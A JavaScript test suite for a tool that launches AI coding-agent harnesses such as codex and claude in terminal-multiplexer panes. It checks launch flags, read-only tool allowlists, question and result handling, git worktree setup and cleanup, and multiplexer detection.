import { afterEach, beforeEach, expect, test } from "bun:test";
import {
  chmodSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, symlinkSync, utimesSync, writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { spawnSync } from "node:child_process";
import { isAbsolute, join } from "node:path";
import { worker, workerKickoff } from "../plugins/pstack/skills/poteto-mode/scripts/foreign-launch.mjs";
import {
  askParent, briefText, close, closeFinished, detectMux, detectedMuxes, harnessArgs, launch, launchPrompt, list, main, nudgePrompt, panesRoot, peek, script, selfState, send, sh, waitFor,
} from "../plugins/pstack/skills/poteto-mode/scripts/pane-agent.mjs";

let root;
let brief;
beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), "pstack-pane-"));
  brief = join(root, "task.md");
  writeFileSync(brief, "Review the diff.\n");
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

const panesDir = () => join(root, "panes");
const runDir = (name = "arena-a") => join(panesDir(), name);
const write = (file, body, name = "arena-a") => writeFileSync(join(runDir(name), file), body);
const age = (file, seconds, name = "arena-a") => {
  const then = new Date(Date.now() - seconds * 1000);
  utimesSync(join(runDir(name), file), then, then);
};
const savedState = (name = "arena-a") => JSON.parse(readFileSync(join(runDir(name), "state.json"), "utf8"));

const xdgEnv = () => ({
  HOME: join(root, "home"),
  XDG_CONFIG_HOME: join(root, "xdg-config"),
  XDG_STATE_HOME: join(root, "xdg-state"),
});
const herdrEnv = (extra = {}) => ({ ...xdgEnv(), PSTACK_PANES_DIR: panesDir(), HERDR_ENV: "1", HERDR_WORKSPACE_ID: "wP", ...extra });
const tuiosSelf = "98db8226-1829-468e-89a8-41a2baa0ddab";
const tuiosEnv = (extra = {}) => ({ ...xdgEnv(), PSTACK_PANES_DIR: panesDir(), TUIOS_ENV: "1", TUIOS_SESSION: "work", TUIOS_PANE_ID: tuiosSelf, ...extra });
const tmuxEnv = (extra = {}) => ({ ...xdgEnv(), PSTACK_PANES_DIR: panesDir(), TMUX: "/tmp/tmux-501/default,1,0", TMUX_PANE: "%0", ...extra });
const rexSelf = "block:01a1b285-e909-7a06-8e98-c0a309ac3b94";
const rexEnv = (extra = {}) => ({ ...xdgEnv(), PSTACK_PANES_DIR: panesDir(), REX_SESSION: "session:s1", REX_BLOCK: rexSelf, REX_SERVER: "unix:///rex.sock", ...extra });

const fakeClock = () => {
  let now = 0;
  return { now: () => now, sleep: (ms) => { now += ms; } };
};

const obs = (state, { at = 0, changedAt = at === null ? null : new Date(at).toISOString(), activeAt = changedAt, now = new Date(at ?? 0).toISOString() } = {}) => ({
  state,
  changedAt,
  activeAt,
  now,
});

function nextFrom(seq, counters, key, ...args) {
  if (Array.isArray(seq)) {
    const n = counters.get(key) ?? 0;
    counters.set(key, n + 1);
    const item = seq[Math.min(n, seq.length - 1)];
    return typeof item === "function" ? item(...args) : item;
  }
  return typeof seq === "function" ? seq(...args) : seq;
}

function makeDriver(id = "herdr", handlers = {}) {
  const counters = new Map();
  const calls = { open: [], split: [], send: [], keys: [], capture: [], status: [], alive: [], close: [], adopt: [], isCurrent: [] };
  const live = new Set();
  let seq = 0;

  const driver = {
    id,
    async available(host) {
      return typeof handlers.available === "function" ? handlers.available(host) : handlers.available ?? true;
    },
    async find() { return null; },
    async epoch() { return "test-epoch"; },
    reportsState() { return id !== "tmux"; },
    async open(host, opts) {
      const ref = handlers.open
        ? await nextFrom(handlers.open, counters, "open", host, opts)
        : `${id}:ref:open-${++seq}`;
      calls.open.push({ host, opts, ref });
      live.add(ref);
      return ref;
    },
    async split(session, pane) {
      const ref = handlers.split
        ? await nextFrom(handlers.split, counters, "split", session, pane)
        : `${id}:ref:split-${++seq}`;
      calls.split.push({ session, pane, ref });
      live.add(ref);
      return ref;
    },
    async send(session, text, opts) {
      calls.send.push({ session, text, opts });
      if (handlers.send) return nextFrom(handlers.send, counters, "send", session, text, opts);
    },
    async keys(session, keys) {
      calls.keys.push({ session, keys });
      if (handlers.keys) return nextFrom(handlers.keys, counters, "keys", session, keys);
    },
    async capture(session, opts) {
      calls.capture.push({ session, opts });
      if (handlers.capture !== undefined) return nextFrom(handlers.capture, counters, "capture", session, opts);
      return "screen line one\nscreen line two\n\n";
    },
    async status(session) {
      calls.status.push({ session });
      if (handlers.status !== undefined) return nextFrom(handlers.status, counters, "status", session);
      return obs("unknown", { changedAt: null, activeAt: null });
    },
    async alive(session) {
      calls.alive.push({ session });
      if (handlers.alive !== undefined) return nextFrom(handlers.alive, counters, "alive", session);
      return live.has(session);
    },
    async close(session) {
      calls.close.push({ session });
      if (handlers.close) {
        const res = await nextFrom(handlers.close, counters, "close", session);
        live.delete(session);
        return res;
      }
      live.delete(session);
    },
    async adopt(host, nativeId) {
      calls.adopt.push({ host, nativeId });
      if (handlers.adopt !== undefined) {
        const ref = typeof handlers.adopt === "function"
          ? await handlers.adopt(host, nativeId)
          : handlers.adopt instanceof Map
            ? (handlers.adopt.get(nativeId) ?? null)
            : (handlers.adopt?.[nativeId] ?? null);
        if (ref) live.add(ref);
        return ref;
      }
      return null;
    },
    async isCurrent(session) {
      calls.isCurrent.push({ session });
      if (handlers.isCurrent !== undefined) {
        return typeof handlers.isCurrent === "function"
          ? Boolean(await handlers.isCurrent(session))
          : handlers.isCurrent instanceof Set
            ? handlers.isCurrent.has(session)
            : typeof handlers.isCurrent === "string"
              ? handlers.isCurrent === session
              : Boolean(handlers.isCurrent);
      }
      return false;
    },
  };
  return { driver, calls, live };
}

function driverMap(entries) {
  return async (muxId) => {
    const d = entries[muxId];
    if (!d) throw new Error(`no test driver for ${muxId}`);
    return d;
  };
}

function scripted(rules) {
  const calls = [];
  const counters = new Map();
  const runner = (cmd, args, opts) => {
    calls.push([cmd, ...args]);
    const key = Object.keys(rules).find((k) => `${cmd} ${args.join(" ")}`.startsWith(k));
    if (!key) throw new Error(`unscripted call: ${cmd} ${args.join(" ")}`);
    let rule = rules[key];
    if (Array.isArray(rule)) {
      const n = counters.get(key) ?? 0;
      counters.set(key, n + 1);
      rule = rule[Math.min(n, rule.length - 1)];
    }
    return typeof rule === "function" ? rule(args, opts) : rule;
  };
  return { runner, calls };
}

const text = (stdout) => ({ status: 0, stdout, stderr: "" });
const options = (extra = {}) => ({
  name: "arena-a", harness: "codex", model: "gpt-6.1-sol", effort: "xhigh", brief, cwd: root, ...extra,
});

const doneDriver = (id = "herdr", extra = {}) => makeDriver(id, {
  status: () => { write("result.md", "verdict: ok\n"); return obs("done", { at: 1000 }); },
  ...extra,
});

test("harnessArgs builds each harness's launch flags from the registry", () => {
  const run = "/tmp/panes/arena-a";
  expect(harnessArgs("codex", { model: "gpt-6.1-sol", effort: "xhigh", access: "read", run })).toEqual([
    "-m", "gpt-6.1-sol", "-c", "model_reasoning_effort=xhigh", "-a", "never", "-s", "workspace-write",
    "-c", "sandbox_workspace_write.network_access=true", "--add-dir", run,
  ]);
  const network = ["-c", "sandbox_workspace_write.network_access=true"];
  expect(harnessArgs("codex", { model: "m", effort: null, access: "write", run }).join(" ")).toContain(network.join(" "));
  expect(harnessArgs("muse", { model: "m", effort: null, access: "read", run }).join(" ")).toContain("--sandbox-network enabled");
  const claude = harnessArgs("claude", { model: "claude-opus-5-5", effort: null, access: "read", run });
  expect(claude.slice(0, 4)).toEqual(["--model", "claude-opus-5-5", "--permission-mode", "dontAsk"]);
  expect(claude).not.toContain("--effort");
  expect(claude[5]).toContain(`Edit(/${run}/question.md),Edit(/${run}/result.md)`);
  expect(claude).toContain("AskUserQuestion");
  const writer = harnessArgs("claude", { model: "m", effort: "max", access: "write", run });
  expect(writer).toContain("--effort");
  expect(writer.join(" ")).toContain("Edit,Write,Bash");
});

test("the claude read profile allows asking the parent and no other new command", () => {
  const args = harnessArgs("claude", { model: "m", effort: null, access: "read", run: "/tmp/panes/arena-a" });
  expect(args[args.indexOf("--allowedTools") + 1].split(",")).toEqual([
    "Read", "Grep", "Glob", "Edit(//tmp/panes/arena-a/question.md)", "Edit(//tmp/panes/arena-a/result.md)", "Bash(git diff:*)", "Bash(git log:*)", "Bash(git show:*)",
    "Bash(git status:*)", "Bash(git blame:*)", "Bash(git rev-parse:*)", "Bash(git ls-files:*)", "Bash(git grep:*)",
    "Bash(rg:*)", "Bash(ls:*)", "Bash(wc:*)", `Bash(node ${script} ask-parent:*)`,
  ]);
});

test("a brief with a parent names the agent and tells it to ask the parent pane, then end its turn", () => {
  const run = join(root, "a");
  const out = briefText("x", { run, access: "write", name: "arena-a", parent: { mux: "herdr", pane: "herdr:1:parent" } });
  expect(out).toContain("You are pane agent arena-a.");
  expect(out).toContain(`run \`node ${script} ask-parent --run ${run}\`, and end your turn. If that command fails, end your turn anyway`);
  expect(out).toContain("## Launching your own pane agents");
  expect(out).toContain("so `--name fix` launches `arena-a-fix`. Every later `send`, `wait`, `peek`, and `close` takes the full name the launch printed.");
  expect(out).toContain(`node ${script} send --name <full-name> --text <answer> --answer <questionId>`);
  expect(briefText("x", { run, access: "read", name: "arena-a", parent: null })).not.toContain("ask-parent");
});

test("the brief prepends the worker.md kickoff line and carries the pane protocol with this agent's paths", () => {
  const run = join(root, "a");
  expect(worker.endsWith(join("skills", "poteto-mode", "worker.md"))).toBe(true);
  expect(existsSync(worker)).toBe(true);
  expect(workerKickoff).toBe(`Read ${worker} before anything else.`);
  const out = briefText("Do the thing.\n", { run, access: "read" });
  expect(out.startsWith(`${workerKickoff}\n\nDo the thing.\n\n## Pane protocol\n`)).toBe(true);
  expect(out).toContain(`${join("skills", "poteto-mode", "SKILL.md")} before working`);
  expect(out).toContain(`write only the question to ${join(run, "question.md")}`);
  expect(out).toContain(`write your complete final report to ${join(run, "result.md")}`);
  expect(out).toContain(`Do not modify any file except ${join(run, "result.md")} and ${join(run, "question.md")}.`);
  expect(briefText("x", { run, access: "write" })).toContain("Change only what the task assigns");
});

test("briefText deduplicates an existing worker.md kickoff line and still prepends when worker.md appears only in the body", () => {
  const run = join(root, "a");
  const already = briefText(`${workerKickoff}\n\nDo the thing.\n`, { run, access: "read" });
  expect(already.startsWith(`${workerKickoff}\n\nDo the thing.\n\n## Pane protocol\n`)).toBe(true);
  expect(already.split("worker.md").length - 1).toBe(1);

  const windowsStyle = "\r\n  \r\n   read C:\\Users\\dev\\poteto-mode\\worker.md BEFORE ANYTHING ELSE  \r\n\r\nDo the thing.\r\n";
  const deduped = briefText(windowsStyle, { run, access: "read" });
  expect(deduped.startsWith(`${windowsStyle.trimEnd()}\n\n## Pane protocol\n`)).toBe(true);
  expect(deduped.split("before anything else").length - 1).toBe(0);

  const bodyMention = briefText("Edit plugins/pstack/skills/poteto-mode/worker.md to clarify PR rules.\n", { run, access: "write" });
  expect(bodyMention.startsWith(`${workerKickoff}\n\nEdit plugins/pstack/skills/poteto-mode/worker.md`)).toBe(true);

  const laterLine = briefText("Review the diff.\n\nRead /tmp/poteto-mode/worker.md before anything else.\n", { run, access: "read" });
  expect(laterLine.startsWith(`${workerKickoff}\n\nReview the diff.\n`)).toBe(true);
});

test("herdr launch opens one named window through the driver and returns the result", async () => {
  const { driver, calls } = doneDriver("herdr");
  const out = await launch(options(), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() });
  expect(out).toMatchObject({ verdict: "done", result: "verdict: ok\n", name: "arena-a", mux: "herdr", harness: "codex" });
  expect(calls.open).toHaveLength(1);
  expect(calls.open[0].host).toBeNull();
  expect(calls.open[0].opts).toMatchObject({ name: "arena-a", cwd: root, mode: "window", focus: false });
  const argv = calls.open[0].opts.windows[0].panes[0].argv;
  expect(argv[0]).toBe("codex");
  expect(argv).toEqual(expect.arrayContaining(["-m", "gpt-6.1-sol", "-a", "never", "-s", "workspace-write", "sandbox_workspace_write.network_access=true"]));
  expect(argv.at(-1)).toContain("brief.md");
  expect(readFileSync(join(runDir(), "brief.md"), "utf8")).toContain("Review the diff.");
  expect(savedState().ids.pane).toBe(calls.open[0].ref);
});

test("a question written after a draft result is pending, and send answers it, clearing both files", async () => {
  const { driver, calls } = makeDriver("herdr", {
    status: [
      () => { write("result.md", "status\n"); age("result.md", 60); write("question.md", "Which branch?\n"); return obs("done", { at: 1000 }); },
      obs("done", { at: 1000 }),
      () => {
        expect(existsSync(join(runDir(), "question.md"))).toBe(false);
        expect(existsSync(join(runDir(), "result.md"))).toBe(false);
        write("result.md", "final\n");
        return obs("done", { at: 5000 });
      },
    ],
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  const first = await launch(options(), deps);
  expect(first).toMatchObject({ verdict: "question", question: "Which branch?\n" });
  const second = await send("arena-a", { text: "main" }, deps);
  expect(second).toMatchObject({ verdict: "done", result: "final\n" });
  expect(calls.send.at(-1)).toMatchObject({ text: "main", opts: { submit: true, paste: true } });
});

test("a question the human answered in the pane no longer masks the result written after it", async () => {
  const { driver } = makeDriver("herdr", {
    status: [
      () => { write("question.md", "Which branch?\n"); return obs("done", { at: 1000 }); },
      () => { write("result.md", "final\n"); age("question.md", 60); return obs("done", { at: 5000 }); },
    ],
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  expect(await launch(options(), deps)).toMatchObject({ verdict: "question" });
  expect(await waitFor("arena-a", {}, deps)).toMatchObject({ verdict: "done", result: "final\n" });
});

test("a relative pane directory is resolved before it reaches the brief or the harness flags", () => {
  const resolved = panesRoot({ PSTACK_PANES_DIR: "relative/panes" });
  expect(isAbsolute(resolved)).toBe(true);
  expect(resolved.endsWith(join("relative", "panes"))).toBe(true);
});

test("a blocked TUI comes back as a blocked verdict with the screen, without typing", async () => {
  const { driver, calls } = makeDriver("herdr", { status: obs("blocked", { at: 1000 }) });
  const out = await launch(options(), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() });
  expect(out).toMatchObject({ verdict: "blocked", screen: "screen line one\nscreen line two" });
  expect(calls.send).toHaveLength(0);
});

test("a turn that ends with neither file is nudged once, then reported as no_result", async () => {
  const clock = fakeClock();
  const { driver, calls } = makeDriver("herdr", {
    status: [
      obs("working", { at: 1000 }),
      obs("done", { at: 2000 }),
      obs("done", { at: 2000 }),
      obs("working", { at: 3000 }),
      obs("done", { at: 4000 }),
    ],
  });
  const out = await launch(options(), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock });
  expect(out.verdict).toBe("no_result");
  expect(calls.send).toHaveLength(1);
  expect(calls.send[0].text).toBe(nudgePrompt(runDir()));
});

test("each text the parent sends starts a turn with its own reminder", async () => {
  const clock = fakeClock();
  const { driver, calls } = makeDriver("herdr", {
    status: [
      obs("working", { at: 1000 }),
      obs("done", { at: 2000 }),
      obs("done", { at: 2000 }),
      obs("working", { at: 3000 }),
      obs("done", { at: 4000 }),
      obs("done", { at: 4000 }),
      obs("working", { at: 5000 }),
      obs("done", { at: 6000 }),
      obs("done", { at: 6000 }),
      obs("working", { at: 7000 }),
      obs("done", { at: 8000 }),
    ],
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock };
  expect((await launch(options(), deps)).verdict).toBe("no_result");
  expect(calls.send).toHaveLength(1);
  expect((await send("arena-a", { text: "try again" }, deps)).verdict).toBe("no_result");
  expect(calls.send.map((c) => c.text)).toEqual([nudgePrompt(runDir()), "try again", nudgePrompt(runDir())]);
});

test("a dropped first prompt recovers when the nudge lands", async () => {
  const { driver } = makeDriver("herdr", {
    status: [
      obs("working", { at: 1000 }),
      obs("done", { at: 2000 }),
      obs("done", { at: 2000 }),
      () => { write("result.md", "late\n"); return obs("done", { at: 4000 }); },
    ],
  });
  expect(await launch(options(), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() }))
    .toMatchObject({ verdict: "done", result: "late\n" });
});

test("a wait timeout reports timeout with the screen", async () => {
  const { driver } = makeDriver("herdr", { status: obs("working", { at: 0 }) });
  expect(await launch(options({ timeoutMs: 1000 }), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() }))
    .toMatchObject({ verdict: "timeout", screen: expect.stringContaining("screen line") });
});

test("wait resumes a blocked agent and peek reads its screen", async () => {
  const { driver } = makeDriver("herdr", {
    status: [
      obs("blocked", { at: 1000 }),
      () => { write("result.md", "after human answered\n"); return obs("done", { at: 5000 }); },
    ],
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  expect((await launch(options(), deps)).verdict).toBe("blocked");
  expect(await waitFor("arena-a", {}, deps)).toMatchObject({ verdict: "done", result: "after human answered\n" });
  expect((await peek("arena-a", deps)).screen).toContain("screen line one");
});

test("peek strips ANSI escape codes from driver capture output", async () => {
  const { driver } = makeDriver("herdr", {
    status: () => { write("result.md", "ok\n"); return obs("done", { at: 1000 }); },
    capture: "\x1b[32mTrust this folder?\x1b[0m\n\n",
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  expect((await peek("arena-a", deps)).screen).toBe("Trust this folder?");
});

test("send --keys normalizes key names, waits out the blocked state, then settles", async () => {
  const { driver, calls } = makeDriver("herdr", {
    status: [
      obs("blocked", { at: 1000 }),
      obs("blocked", { at: 1000 }),
      obs("working", { at: 2000 }),
      obs("working", { at: 2000 }),
      () => { write("result.md", "approved\n"); return obs("done", { at: 4000 }); },
    ],
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  const out = await send("arena-a", { keys: "Down esc Enter C-c y" }, deps);
  expect(out.verdict).toBe("done");
  expect(calls.keys[0].keys).toEqual(["Down", "Escape", "Enter", "C-c", "y"]);
});

test("close removes the window and the run directory, or keeps the directory on request", async () => {
  const { driver, calls } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  expect((await list(deps)).map((a) => a.name)).toEqual(["arena-a"]);
  const kept = await close("arena-a", { keep: true }, deps);
  expect(kept.closed).toBe(true);
  expect(existsSync(join(runDir(), "result.md"))).toBe(true);
  await close("arena-a", {}, deps);
  expect(calls.close.map((c) => c.session)).toEqual([calls.open[0].ref, calls.open[0].ref]);
  expect(existsSync(runDir())).toBe(false);
  expect(await list(deps)).toEqual([]);
});

test("a failed launch tears down its window and run directory", async () => {
  const { driver, calls } = makeDriver("herdr", {
    open: () => { throw new Error("workspace_not_found: no such workspace"); },
  });
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await expect(launch(options(), deps)).rejects.toThrow("workspace_not_found");
  expect(calls.close).toHaveLength(0);
  expect(existsSync(runDir())).toBe(false);
  expect(await list(deps)).toEqual([]);
});

const gitIn = (cwd, ...args) => {
  const r = spawnSync("git", ["-C", cwd, ...args], { encoding: "utf8" });
  if (r.status !== 0) throw new Error(r.stderr);
  return r.stdout.trim();
};
function repo() {
  const dir = join(realpathSync(root), "repo");
  mkdirSync(dir);
  gitIn(dir, "init", "-q", "-b", "main");
  writeFileSync(join(dir, "a.txt"), "committed\n");
  gitIn(dir, "add", "a.txt");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "init");
  return dir;
}
const branches = (dir) => gitIn(dir, "branch", "--format=%(refname:short)").split("\n");

test("a write launch runs in a new lane worktree of the committed HEAD, and close removes it with its unused branch", async () => {
  const dir = repo();
  writeFileSync(join(dir, "a.txt"), "uncommitted\n");
  const { driver, calls } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  const out = await launch(options({ access: "write", cwd: dir, pr: "115" }), deps);
  const tree = `${dir}__worktrees/repr115-arena-a`;
  expect(out).toMatchObject({ verdict: "done", worktree: tree, route: "lane" });
  expect(savedState().worktree).toMatchObject({ path: tree, branch: "pstack/arena-a", lane: "repr115-arena-a", opened: true });
  const laneJsonPath = join(gitIn(tree, "rev-parse", "--git-dir"), "lane.json");
  expect(existsSync(laneJsonPath)).toBe(true);
  expect(JSON.parse(readFileSync(laneJsonPath, "utf8"))).toMatchObject({ handle: "repr115-arena-a", branch: "pstack/arena-a", mux: "herdr" });
  expect(calls.open[0].opts.cwd).toBe(tree);
  expect(readFileSync(join(tree, "a.txt"), "utf8")).toBe("committed\n");
  expect(gitIn(tree, "branch", "--show-current")).toBe("pstack/arena-a");
  expect((await list(deps))[0].worktree).toBe(tree);
  expect((await close("arena-a", {}, deps)).worktree).toEqual({ path: tree, removed: true, branch: null });
  expect(existsSync(tree)).toBe(false);
  expect(branches(dir)).toEqual(["main"]);
  expect(readFileSync(join(dir, "a.txt"), "utf8")).toBe("uncommitted\n");
});

test("close keeps a dirty worktree and a committed branch's worktree while closing their sessions", async () => {
  const dir = repo();
  const { driver, calls } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options({ access: "write", cwd: dir }), deps);
  const tree = `${dir}__worktrees/re-arena-a`;
  writeFileSync(join(tree, "a.txt"), "worker edit\n");
  const dirtyClosed = await close("arena-a", {}, deps);
  expect(dirtyClosed).toMatchObject({ closed: true, kept: null, worktree: { path: tree, removed: false, branch: "pstack/arena-a" } });
  expect(calls.close).toHaveLength(1);
  expect(readFileSync(join(tree, "a.txt"), "utf8")).toBe("worker edit\n");
  gitIn(tree, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-am", "work");
  gitIn(dir, "worktree", "remove", tree);

  const driverB = makeDriver("herdr", {
    status: () => { write("result.md", "r\n", "arena-b"); return obs("done", { at: 1000 }); },
  });
  const depsB = { driverFor: driverMap({ herdr: driverB.driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options({ access: "write", cwd: dir, name: "arena-b" }), depsB);
  const second = `${dir}__worktrees/re-arena-b`;
  gitIn(second, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "work");
  const committedClosed = await close("arena-b", {}, depsB);
  expect(committedClosed).toMatchObject({ closed: true, kept: null, worktree: { path: second, removed: false, branch: "pstack/arena-b" } });
  expect(driverB.calls.close).toHaveLength(1);
  expect(existsSync(second)).toBe(true);
  expect(branches(dir)).toEqual(["main", "pstack/arena-a", "pstack/arena-b"]);
});

test("close --discard removes a worktree with uncommitted changes and commits, and deletes only its own branch", async () => {
  const dir = repo();
  const { driver } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options({ access: "write", cwd: dir }), deps);
  const tree = `${dir}__worktrees/re-arena-a`;
  gitIn(tree, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "work");
  gitIn(tree, "switch", "-q", "-c", "release");
  writeFileSync(join(tree, "a.txt"), "worker edit\n");
  expect((await close("arena-a", { discard: true }, deps)).worktree).toEqual({ path: tree, removed: true, branch: null });
  expect(existsSync(tree)).toBe(false);
  expect(branches(dir)).toEqual(["main", "release"]);
  await expect(close("arena-a", { keep: true, discard: true }, deps)).rejects.toThrow("--keep or --discard");
});

test("--in-place and read access run in the given directory with no worktree", async () => {
  const dir = repo();
  const { driver, calls } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  const out = await launch(options({ access: "write", cwd: dir, inPlace: true }), deps);
  expect(out.worktree).toBeUndefined();
  expect(calls.open[0].opts.cwd).toBe(dir);
  await close("arena-a", {}, deps);
  await launch(options({ cwd: dir }), deps);
  expect(existsSync(`${dir}__worktrees`)).toBe(false);
  expect(branches(dir)).toEqual(["main"]);
});

test("a relaunch under a name whose worktree or branch is left over is refused before any pane opens", async () => {
  const dir = repo();
  const { driver } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options({ access: "write", cwd: dir }), deps);
  writeFileSync(join(`${dir}__worktrees/re-arena-a`, "a.txt"), "worker edit\n");
  await close("arena-a", {}, deps);

  const again = doneDriver("herdr");
  await expect(launch(options({ access: "write", cwd: dir }), { driverFor: driverMap({ herdr: again.driver }), env: herdrEnv(), clock: fakeClock() }))
    .rejects.toThrow("left from an earlier arena-a");
  expect(again.calls.open).toEqual([]);
  expect(existsSync(runDir())).toBe(false);
  expect(readFileSync(join(`${dir}__worktrees/re-arena-a`, "a.txt"), "utf8")).toBe("worker edit\n");
});

test("a write launch from a subdirectory starts in the same subdirectory of its worktree", async () => {
  const dir = repo();
  mkdirSync(join(dir, "pkg"));
  writeFileSync(join(dir, "pkg", "b.txt"), "b\n");
  gitIn(dir, "add", "pkg");
  gitIn(dir, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "pkg");
  const { driver } = doneDriver("herdr");
  await launch(options({ access: "write", cwd: join(dir, "pkg") }), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() });
  expect(savedState().cwd).toBe(`${dir}__worktrees/re-arena-a/pkg`);
  expect(readFileSync(join(runDir(), "agent.sh"), "utf8")).toContain("cd 'pkg' && exec ");
});

test("a nested write launch runs in its parent agent's directory with no worktree", async () => {
  const dir = repo();
  let currentRef = null;
  const { driver } = makeDriver("herdr", {
    status: (ref) => {
      const name = ref.endsWith("-1") ? "arena-a" : "arena-a-fix";
      write("result.md", "r\n", name);
      return obs("done", { at: 1000 });
    },
    isCurrent: (ref) => ref === currentRef,
    adopt: (host, id) => (id === "wP:p2" ? currentRef : null),
  });
  const deps = (env) => ({ driverFor: driverMap({ herdr: driver }), env, clock: fakeClock() });
  await launch(options({ cwd: dir }), deps(herdrEnv()));
  currentRef = savedState().ids.pane;
  const childEnv = herdrEnv({ HERDR_PANE_ID: "wP:p2" });
  const out = await launch(options({ name: "fix", access: "write", cwd: dir }), deps(childEnv));
  expect(out).toMatchObject({ name: "arena-a-fix" });
  expect(out.worktree).toBeUndefined();
  expect(existsSync(`${dir}__worktrees`)).toBe(false);
  expect(readFileSync(join(runDir("arena-a"), "brief.md"), "utf8")).not.toContain("not in worktrees of their own");
  expect(readFileSync(join(runDir("arena-a-fix"), "brief.md"), "utf8")).toContain("not in worktrees of their own");
});

test("a write launch outside a git repository is refused before any pane opens", async () => {
  const { driver, calls } = doneDriver("herdr");
  await expect(launch(options({ access: "write" }), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() }))
    .rejects.toThrow("git rev-parse");
  expect(calls.open).toEqual([]);
  expect(existsSync(runDir())).toBe(false);
});

test("a failed write launch removes its worktree and branch", async () => {
  const dir = repo();
  const { driver } = makeDriver("herdr", { open: () => { throw new Error("no codex"); } });
  await expect(launch(options({ access: "write", cwd: dir }), { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() }))
    .rejects.toThrow("no codex");
  expect(existsSync(`${dir}__worktrees/re-arena-a`)).toBe(false);
  expect(branches(dir)).toEqual(["main"]);
});

test("launch refuses bad input before touching a multiplexer", async () => {
  const { driver, calls } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await expect(launch(options({ name: "Arena A" }), deps)).rejects.toThrow("--name must match");
  await expect(launch(options({ harness: "nope" }), deps)).rejects.toThrow("--harness must be one of");
  await expect(launch(options({ effort: "turbo", harness: "claude", model: "m" }), deps)).rejects.toThrow("Unsupported claude effort");
  await expect(launch(options({ effort: "high", harness: "opencode", model: "openai/gpt-6.1-sol" }), deps)).rejects.toThrow("opencode takes no effort setting");
  await expect(launch(options({ effort: "xhigh", harness: "agy", model: "gemini-3.8-flash" }), deps)).rejects.toThrow("Unsupported agy effort for launch: xhigh (use low, medium, high)");
  await expect(launch(options({ brief: join(root, "missing.md") }), deps)).rejects.toThrow("--brief must name an existing file");
  await expect(launch(options({ access: "root" }), deps)).rejects.toThrow("--access is read or write");
  expect(calls.open).toEqual([]);
});

test("a second launch under a live name is refused", async () => {
  const { driver } = doneDriver("herdr");
  const deps = { driverFor: driverMap({ herdr: driver }), env: herdrEnv(), clock: fakeClock() };
  await launch(options(), deps);
  await expect(launch(options(), deps)).rejects.toThrow("already exists");
});

test("detectMux and detectedMuxes use the installed lane detector", async () => {
  expect(await detectMux({ HERDR_ENV: "1" })).toBe("herdr");
  expect(await detectMux({ TUIOS_ENV: "1" })).toBe("tuios");
  expect(await detectMux({}, "tuios")).toBe("tuios");
  await expect(detectMux({ HERDR_ENV: "1", TUIOS_ENV: "1" })).rejects.toThrow("pass --mux");
  await expect(detectMux({})).rejects.toThrow("not running inside a supported multiplexer");
  const rex = { REX_SESSION: "session:x", REX_BLOCK: "block:y" };
  expect(await detectMux(rex)).toBe("rex");
  expect(await detectMux({ ...rex, HERDR_ENV: "1" })).toBe("herdr");
  expect(await detectMux({ ...rex, TMUX: "/tmp/t,1,0", TMUX_PANE: "%0" })).toBe("tmux");
  await expect(detectMux({ ...rex, HERDR_ENV: "1", TUIOS_ENV: "1" })).rejects.toThrow("pass --mux tuios or --mux herdr");
  const rexBlockOnly = { REX_BLOCK: "block:y" };
  expect(await detectMux(rexBlockOnly)).toBe("rex");
  expect(await detectMux({ ...rexBlockOnly, HERDR_ENV: "1" })).toBe("herdr");
  expect(await detectMux({ ...rexBlockOnly, TMUX: "/tmp/t,1,0", TMUX_PANE: "%0" })).toBe("tmux");

  expect(await detectMux({ TMUX: "/tmp/tmux-501/default,1,0", TMUX_PANE: "%0" })).toBe("tmux");
  await expect(detectMux({ HERDR_ENV: "1", TMUX: "/tmp/tmux-501/default,1,0", TMUX_PANE: "%0" }))
    .rejects.toThrow("multiple multiplexers detected in environment (herdr, tmux)");

